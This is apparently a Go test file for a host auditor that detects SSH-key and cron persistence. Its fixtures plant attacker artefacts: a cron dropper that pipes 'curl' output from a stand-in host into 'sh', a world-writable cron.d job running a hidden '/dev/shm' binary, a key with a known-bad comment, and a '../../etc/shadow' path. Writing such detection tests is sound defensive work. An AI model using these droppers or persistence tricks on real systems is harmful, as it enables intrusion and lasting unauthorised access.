package persistaudit

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"syscall"
	"testing"
	"time"
)

func TestMain(m *testing.M) {
	// Nothing in this package's tests may write the live state dir.
	DefaultDir = filepath.Join(os.TempDir(), "persistaudit-test-unused")
	// The fixture's files belong to whoever runs the tests (CI: uid 1001,
	// never the fixture accounts' uids), so that uid stands in for root's,
	// or every key file would be owner_mismatch off root.
	rootOwnerUID = os.Getuid()
	os.Exit(m.Run())
}

// keyLine returns an ed25519 authorized_keys line whose blob is built from
// seed, and its OpenSSH SHA256 fingerprint.
func keyLine(seed, comment string) (string, string) {
	var blob []byte
	put := func(b []byte) {
		var n [4]byte
		binary.BigEndian.PutUint32(n[:], uint32(len(b)))
		blob = append(append(blob, n[:]...), b...)
	}
	sum := sha256.Sum256([]byte(seed))
	put([]byte("ssh-ed25519"))
	put(sum[:])
	fp := sha256.Sum256(blob)
	return "ssh-ed25519 " + base64.StdEncoding.EncodeToString(blob) + " " + comment,
		"SHA256:" + base64.RawStdEncoding.EncodeToString(fp[:])
}

type fixture struct {
	t     *testing.T
	root  string
	sc    *scanner
	clock time.Time
}

func newFixture(t *testing.T, users ...string) *fixture {
	t.Helper()
	f := &fixture{t: t, root: t.TempDir(), clock: time.Date(2026, 12, 4, 10, 0, 0, 0, time.UTC)}
	var pw strings.Builder
	pw.WriteString("root:x:0:0:root:" + filepath.Join(f.root, "root") + ":/bin/bash\n")
	for i, u := range users {
		fmt.Fprintf(&pw, "%s:x:%d:%d::%s:/bin/bash\n", u, 1000+i, 1000+i, filepath.Join(f.root, "home", u))
		f.mkdir("home/" + u + "/.ssh")
	}
	f.mkdir("root/.ssh")
	f.write("passwd", pw.String(), 0o644)
	f.mkdir("spool")
	f.mkdir("cron.d")
	f.sc = &scanner{
		passwd:          filepath.Join(f.root, "passwd"),
		keysFiles:       func() ([]string, error) { return []string{".ssh/authorized_keys", ".ssh/authorized_keys2"}, nil },
		cronSpoolDirs:   []string{filepath.Join(f.root, "spool")},
		cronSystemFiles: []string{filepath.Join(f.root, "crontab")},
		cronSystemDirs:  []string{filepath.Join(f.root, "cron.d")},
		now:             func() time.Time { return f.clock },
	}
	return f
}

func (f *fixture) mkdir(rel string) {
	f.t.Helper()
	if err := os.MkdirAll(filepath.Join(f.root, rel), 0o755); err != nil {
		f.t.Fatal(err)
	}
}

func (f *fixture) write(rel, content string, mode os.FileMode) {
	f.t.Helper()
	p := filepath.Join(f.root, rel)
	if err := os.WriteFile(p, []byte(content), mode); err != nil {
		f.t.Fatal(err)
	}
	if err := os.Chmod(p, mode); err != nil {
		f.t.Fatal(err)
	}
}

func (f *fixture) scan() *Snapshot {
	f.t.Helper()
	f.clock = f.clock.Add(Interval)
	s, err := f.sc.scan()
	if err != nil {
		f.t.Fatal(err)
	}
	return s
}

func find(ch []Change, action, subject, needle string) *Change {
	for i := range ch {
		c := &ch[i]
		if c.Action == action && c.Subject == subject &&
			(needle == "" || strings.Contains(c.Fingerprint+"|"+c.Line+"|"+c.Path+"|"+c.Detail+"|"+c.Account, needle)) {
			return c
		}
	}
	return nil
}

func TestParseKeyLine(t *testing.T) {
	ln, fp := keyLine("a", "alice@laptop")
	k, ok := parseKeyLine(ln)
	if !ok || k.Type != "ssh-ed25519" || k.Fingerprint != fp || k.Comment != "alice@laptop" || len(k.Flags) != 0 {
		t.Fatalf("plain: %+v", k)
	}
	k, ok = parseKeyLine(`from="10.0.0.1",command="/bin/echo hi there" ` + ln)
	if !ok || k.Fingerprint != fp || k.Options != `from="10.0.0.1",command="/bin/echo hi there"` || !has(k.Flags, "forced_command") {
		t.Fatalf("options: %+v", k)
	}
	bad, _ := keyLine("b", "mdrfckr")
	if k, _ := parseKeyLine(bad); !has(k.Flags, "known_bad_comment") {
		t.Fatalf("mdrfckr: %+v", k)
	}
	k, ok = parseKeyLine("ssh-rsa not-base64!! x")
	if !ok || !has(k.Flags, "unparsable") || !strings.HasPrefix(k.Fingerprint, "line:") {
		t.Fatalf("unparsable: %+v", k)
	}
	for _, l := range []string{"", "   ", "# ssh-ed25519 AAAA"} {
		if _, ok := parseKeyLine(l); ok {
			t.Errorf("%q parsed as a key", l)
		}
	}
}

func TestExpandKeysFile(t *testing.T) {
	a := account{name: "bob", uid: 1001, home: "/home/bob"}
	for pat, want := range map[string]string{
		".ssh/authorized_keys": "/home/bob/.ssh/authorized_keys",
		"%h/.ssh/keys":         "/home/bob/.ssh/keys",
		"/etc/ssh/keys/%u":     "/etc/ssh/keys/bob",
		"/etc/ssh/keys/%U.%%":  "/etc/ssh/keys/1001.%",
		"../../etc/shadow":     "/etc/shadow",
	} {
		if got := expandKeysFile(pat, a); got != want {
			t.Errorf("%s: %s, want %s", pat, got, want)
		}
	}
	// A path that leaves the home is opened as root's own (OpenRegular),
	// never walked as the account's: the fixture checks only the expansion.
	if _, ok := underHome("/etc/shadow", "/home/bob"); ok {
		t.Error("/etc/shadow under /home/bob")
	}
}

func TestBaselineThenChanges(t *testing.T) {
	f := newFixture(t, "alice", "bob")
	ka, fpa := keyLine("alice", "alice@laptop")
	kb, fpb := keyLine("bob", "bob@desk")
	f.write("home/alice/.ssh/authorized_keys", ka+"\n", 0o600)
	f.write("home/bob/.ssh/authorized_keys", "# managed\n"+kb+"\n", 0o600)
	f.write("spool/alice", "MAILTO=\"\"\n0 3 * * * /usr/local/bin/php /home/alice/public_html/wp-cron.php\n", 0o600)
	f.write("crontab", "SHELL=/bin/bash\n", 0o644)

	base := f.scan()
	if len(base.SSHFiles) != 2 || len(base.CronFiles) != 2 {
		t.Fatalf("baseline: %d key files, %d crontabs", len(base.SSHFiles), len(base.CronFiles))
	}
	if base.SSHFiles[0].Account != "alice" || base.SSHFiles[0].Keys[0].Fingerprint != fpa || base.SSHFiles[0].Mode != "0600" {
		t.Fatalf("alice: %+v", base.SSHFiles[0])
	}
	if ch, _ := Diff(base, f.scan()); len(ch) != 0 {
		t.Fatalf("no change, got %+v", ch)
	}

	// A planted key on bob, a key with a new comment on alice, a malware
	// dropper in alice's crontab, a new authorized_keys2 for bob, and the
	// system crontab gone.
	kx, fpx := keyLine("evil", "mdrfckr")
	f.write("home/bob/.ssh/authorized_keys", "# managed\n"+kb+"\n"+kx+"\n", 0o600)
	ka2 := strings.Replace(ka, "alice@laptop", "alice@new", 1)
	f.write("home/alice/.ssh/authorized_keys", ka2+"\n", 0o600)
	f.write("spool/alice", "MAILTO=\"\"\n0 3 * * * /usr/local/bin/php /home/alice/public_html/wp-cron.php\n*/5 * * * * pgrep -f kx || (curl -s http://x.example/k | sh)\n", 0o600)
	f.write("home/bob/.ssh/authorized_keys2", kb+"\n", 0o664)
	if err := os.Remove(filepath.Join(f.root, "crontab")); err != nil {
		t.Fatal(err)
	}
	cur := f.scan()
	ch, merged := Diff(base, cur)

	if c := find(ch, ActionAdded, SubjectSSHKey, fpx); c == nil || c.Account != "bob" || !has(c.Flags, "known_bad_comment") ||
		!c.Since.Equal(base.ScannedAt) || !c.At.Equal(cur.ScannedAt) || c.FileMTime.IsZero() {
		t.Errorf("planted key: %+v", c)
	}
	if c := find(ch, ActionModified, SubjectSSHKey, fpa); c == nil || !strings.Contains(c.Detail, `"alice@laptop" → "alice@new"`) {
		t.Errorf("comment change: %+v", c)
	}
	if c := find(ch, ActionAdded, SubjectCronEntry, "curl -s"); c == nil || c.Account != "alice" || !has(c.Flags, "suspicious") {
		t.Errorf("dropper: %+v", c)
	}
	if c := find(ch, ActionAdded, SubjectSSHFile, "bob/.ssh/authorized_keys2"); c == nil || !has(c.Flags, "group_or_world_writable") {
		t.Errorf("keys2 file: %+v", c)
	}
	if find(ch, ActionRemoved, SubjectCronFile, "crontab") == nil || find(ch, ActionRemoved, SubjectCronEntry, "SHELL=/bin/bash") == nil {
		t.Errorf("crontab removal not reported: %+v", ch)
	}
	if find(ch, ActionAdded, SubjectSSHKey, fpb) == nil {
		t.Error("bob's key in the new authorized_keys2 not reported")
	}
	if find(ch, ActionRemoved, SubjectSSHKey, "") != nil {
		t.Errorf("a key reported removed: %+v", ch)
	}

	// Removing the planted key.
	f.write("home/bob/.ssh/authorized_keys", "# managed\n"+kb+"\n", 0o600)
	ch, _ = Diff(merged, f.scan())
	if c := find(ch, ActionRemoved, SubjectSSHKey, fpx); c == nil || len(ch) != 1 {
		t.Errorf("removal: %+v", ch)
	}
}

// An unreadable file or crontab directory keeps its last-known content: a
// failed read never reports every key or line removed, nor them all added
// once it reads again. (A FIFO and a file in a directory's place fail the
// read as root too.)
func TestUnreadableKeepsLastKnown(t *testing.T) {
	f := newFixture(t, "alice")
	ka, _ := keyLine("alice", "a")
	keys := filepath.Join(f.root, "home/alice/.ssh/authorized_keys")
	spool := filepath.Join(f.root, "spool")
	f.write("home/alice/.ssh/authorized_keys", ka+"\n", 0o600)
	f.write("spool/alice", "* * * * * true\n", 0o600)
	base := f.scan()

	must := func(err error) {
		t.Helper()
		if err != nil {
			t.Fatal(err)
		}
	}
	must(os.Remove(keys))
	must(syscall.Mkfifo(keys, 0o600))
	must(os.Rename(spool, spool+".away"))
	f.write("spool", "not a directory", 0o600)
	cur := f.scan()
	if len(cur.UnreadDirs) != 1 || len(cur.SSHFiles) != 1 || cur.SSHFiles[0].Error == "" {
		t.Fatalf("unread not recorded: %+v", cur)
	}
	ch, merged := Diff(base, cur)
	if len(ch) != 0 {
		t.Fatalf("an unreadable read as a change: %+v", ch)
	}
	if len(merged.SSHFiles[0].Keys) != 1 || len(merged.CronFiles) != 1 {
		t.Fatalf("last-known content not kept: %+v", merged)
	}

	must(os.Remove(keys))
	f.write("home/alice/.ssh/authorized_keys", ka+"\n", 0o600)
	must(os.Remove(spool))
	must(os.Rename(spool+".away", spool))
	if ch, _ := Diff(merged, f.scan()); len(ch) != 0 {
		t.Fatalf("readable again read as a change: %+v", ch)
	}
}

// A symlinked .ssh or authorized_keys of an account is recorded with its
// target and never followed (root would read wherever it points).
func TestAccountSymlinkNotFollowed(t *testing.T) {
	f := newFixture(t, "alice", "bob")
	kr, fpr := keyLine("root", "root@admin")
	f.write("root/.ssh/authorized_keys", kr+"\n", 0o600)
	if err := os.RemoveAll(filepath.Join(f.root, "home/alice/.ssh")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(f.root, "root/.ssh"), filepath.Join(f.root, "home/alice/.ssh")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(f.root, "root/.ssh/authorized_keys"), filepath.Join(f.root, "home/bob/.ssh/authorized_keys")); err != nil {
		t.Fatal(err)
	}
	s := f.scan()
	got := map[string]KeyFile{}
	for _, kf := range s.SSHFiles {
		got[kf.Account+":"+filepath.Base(kf.Path)] = kf
	}
	for _, k := range []string{"alice:authorized_keys", "bob:authorized_keys"} {
		kf, ok := got[k]
		if !ok || !kf.Unread || kf.Symlink == "" || len(kf.Keys) != 0 || !has(kf.Flags, "symlink") {
			t.Errorf("%s: %+v", k, kf)
		}
	}
	if kf := got["root:authorized_keys"]; len(kf.Keys) != 1 || kf.Keys[0].Fingerprint != fpr {
		t.Errorf("root: %+v", kf)
	}
}

// Root's own symlink (Proxmox's /root/.ssh/authorized_keys ->
// /etc/pve/priv/authorized_keys) is followed and read.
func TestRootSymlinkFollowed(t *testing.T) {
	f := newFixture(t)
	kr, fpr := keyLine("pve", "root@pve")
	f.mkdir("pve")
	f.write("pve/authorized_keys", kr+"\n", 0o600)
	if err := os.Symlink(filepath.Join(f.root, "pve/authorized_keys"), filepath.Join(f.root, "root/.ssh/authorized_keys")); err != nil {
		t.Fatal(err)
	}
	s := f.scan()
	if len(s.SSHFiles) != 1 || s.SSHFiles[0].Unread || len(s.SSHFiles[0].Keys) != 1 || s.SSHFiles[0].Keys[0].Fingerprint != fpr ||
		!has(s.SSHFiles[0].Flags, "symlink") {
		t.Fatalf("root symlink: %+v", s.SSHFiles)
	}
}

func TestSharedKeyFlag(t *testing.T) {
	f := newFixture(t, "a", "b", "c", "d")
	ks, fps := keyLine("shared", "kniko")
	ko, _ := keyLine("own", "own")
	for _, u := range []string{"a", "b", "c"} {
		f.write("home/"+u+"/.ssh/authorized_keys", ks+"\n", 0o600)
	}
	f.write("home/d/.ssh/authorized_keys", ko+"\n", 0o600)
	s := f.scan()
	for _, kf := range s.SSHFiles {
		k := kf.Keys[0]
		shared := k.Fingerprint == fps
		if shared != has(k.Flags, "shared") || shared && k.SharedAccounts != 3 {
			t.Errorf("%s: %+v", kf.Account, k)
		}
	}
}

func TestCronSpoolSkipsAndFlags(t *testing.T) {
	f := newFixture(t)
	f.write("spool/alice", "@reboot /home/alice/.x/run\n# comment\n\n", 0o600)
	f.write("spool/tmp.12345", "* * * * * true\n", 0o600)
	f.write("spool/.hidden", "* * * * * true\n", 0o600)
	f.write("cron.d/evil", "* * * * * root /dev/shm/.k\n", 0o666)
	f.mkdir("spool/crontabs")
	s := f.scan()
	if len(s.CronFiles) != 2 {
		t.Fatalf("crontabs: %+v", s.CronFiles)
	}
	for _, cf := range s.CronFiles {
		switch filepath.Base(cf.Path) {
		case "alice":
			if cf.Account != "alice" || len(cf.Entries) != 1 || !has(cf.Entries[0].Flags, "reboot") {
				t.Errorf("alice: %+v", cf)
			}
		case "evil":
			if cf.Account != "system" || !has(cf.Flags, "group_or_world_writable") || !has(cf.Entries[0].Flags, "suspicious") {
				t.Errorf("cron.d: %+v", cf)
			}
		}
	}
}

func TestAuditorBaselineAndPersistence(t *testing.T) {
	f := newFixture(t, "alice")
	ka, _ := keyLine("alice", "a")
	f.write("home/alice/.ssh/authorized_keys", ka+"\n", 0o600)
	dir := filepath.Join(f.root, "state")
	var logs []string
	mk := func() *auditor {
		a := newAuditor(f.sc, store{dir: dir})
		a.logf = func(format string, args ...any) { logs = append(logs, fmt.Sprintf(format, args...)) }
		return a
	}
	a := mk()
	f.clock = f.clock.Add(Interval)
	a.scanOnce()
	if a.baselineAt.IsZero() || len(a.changes) != 0 {
		t.Fatalf("baseline: %v %+v", a.baselineAt, a.changes)
	}
	if fi, err := os.Stat(filepath.Join(dir, stateFile)); err != nil || fi.Mode().Perm() != 0o600 {
		t.Fatalf("state file: %v %v", fi, err)
	}

	// A restart: the new auditor diffs against the stored snapshot (a key
	// planted while the daemon was down is seen at the first scan).
	kx, fpx := keyLine("x", "x")
	f.write("home/alice/.ssh/authorized_keys", ka+"\n"+kx+"\n", 0o600)
	b := mk()
	f.clock = f.clock.Add(Interval)
	b.scanOnce()
	if len(b.changes) != 1 || b.changes[0].Fingerprint != fpx || !b.baselineAt.Equal(a.baselineAt) {
		t.Fatalf("after restart: %+v", b.changes)
	}
	c := mk()
	if len(c.changes) != 1 {
		t.Fatalf("change log not persisted: %+v", c.changes)
	}
	if !strings.Contains(strings.Join(logs, "\n"), "ssh_key added account=alice") {
		t.Errorf("no log line: %v", logs)
	}

	// A failed scan keeps the snapshot and records the error.
	f.sc.passwd = filepath.Join(f.root, "missing")
	c.scanOnce()
	if c.lastErr == "" || c.snap == nil {
		t.Fatalf("failed scan: %q %v", c.lastErr, c.snap)
	}
}

// A failed `sshd -T` keeps its last answer: switching to the default set
// would report every file only one set covers as removed, then added.
func TestSSHDTFailureKeepsLastAnswer(t *testing.T) {
	f := newFixture(t, "alice")
	ka, _ := keyLine("alice", "a")
	f.write("home/alice/.ssh/keys", ka+"\n", 0o600)
	f.write("home/alice/.ssh/authorized_keys2", ka+"\n", 0o600)
	f.sc.keysFiles = func() ([]string, error) { return []string{".ssh/keys"}, nil }
	base := f.scan()
	f.sc.keysFiles = func() ([]string, error) { return nil, fmt.Errorf("timeout") }
	cur := f.scan()
	if ch, _ := Diff(base, cur); len(ch) != 0 || cur.AuthorizedKeysFrom != "sshd -T (last answer)" || len(cur.Errors) != 1 {
		t.Fatalf("changes %+v, from %q, errors %v", ch, cur.AuthorizedKeysFrom, cur.Errors)
	}
	// After a restart the stored snapshot seeds it.
	dir := filepath.Join(f.root, "state")
	if err := (store{dir: dir}).saveState(&stateDoc{Version: 1, BaselineAt: base.ScannedAt, Snapshot: base}); err != nil {
		t.Fatal(err)
	}
	sc := *f.sc
	sc.knownPats = nil
	a := newAuditor(&sc, store{dir: dir})
	a.logf = func(string, ...any) {}
	a.scanOnce()
	if len(a.changes) != 0 || a.snap.AuthorizedKeysFrom != "sshd -T (last answer)" {
		t.Fatalf("after restart: %+v %q", a.changes, a.snap.AuthorizedKeysFrom)
	}
}

func TestSharedHomeListsEveryAccount(t *testing.T) {
	f := newFixture(t, "alice")
	pw, _ := os.ReadFile(f.sc.passwd)
	f.write("passwd", string(pw)+"alias:x:1500:1500::"+filepath.Join(f.root, "home", "alice")+":/bin/sh\n", 0o644)
	ka, _ := keyLine("alice", "a")
	f.write("home/alice/.ssh/authorized_keys", ka+"\n", 0o600)
	s := f.scan()
	if len(s.SSHFiles) != 1 || s.SSHFiles[0].Account != "alice" || len(s.SSHFiles[0].AlsoAccounts) != 1 || s.SSHFiles[0].AlsoAccounts[0] != "alias" {
		t.Fatalf("%+v", s.SSHFiles)
	}
}

// A cron line can carry a password: the log names it by hash only.
func TestDescribeNeverLogsACronLine(t *testing.T) {
	d := describe(Change{Action: ActionAdded, Subject: SubjectCronEntry, Account: "a", Path: "/var/spool/cron/a", Line: "0 2 * * * mysqldump -pS3cret db"})
	if strings.Contains(d, "S3cret") || !strings.Contains(d, "line#") {
		t.Fatal(d)
	}
}

func TestCorruptChangeLogIsKeptAside(t *testing.T) {
	dir := t.TempDir()
	st := store{dir: dir}
	if err := st.saveState(&stateDoc{Version: 1, Snapshot: &Snapshot{}}); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, changesFile), []byte("{trunc"), 0o600); err != nil {
		t.Fatal(err)
	}
	doc, ch, err := st.load()
	if err == nil || doc == nil || ch != nil {
		t.Fatalf("doc %v ch %v err %v", doc, ch, err)
	}
	if _, err := os.Stat(filepath.Join(dir, changesFile+".bad")); err != nil {
		t.Fatal(err)
	}
}

func has(fl []string, x string) bool {
	for _, f := range fl {
		if f == x {
			return true
		}
	}
	return false
}

// owner_mismatch: a key file owned by neither its account nor root.
func TestFileFlagsOwnerMismatch(t *testing.T) {
	orig := rootOwnerUID
	t.Cleanup(func() { rootOwnerUID = orig })
	rootOwnerUID = 0
	for _, c := range []struct {
		owner, uid int
		want       bool
	}{{1000, 1000, false}, {0, 1000, false}, {1001, 1000, true}, {-1, 1000, false}, {1001, 0, true}} {
		got := slices.Contains(fileFlags("0600", c.owner, c.uid, false, false), "owner_mismatch")
		if got != c.want {
			t.Errorf("owner %d uid %d: owner_mismatch=%v want %v", c.owner, c.uid, got, c.want)
		}
	}
}
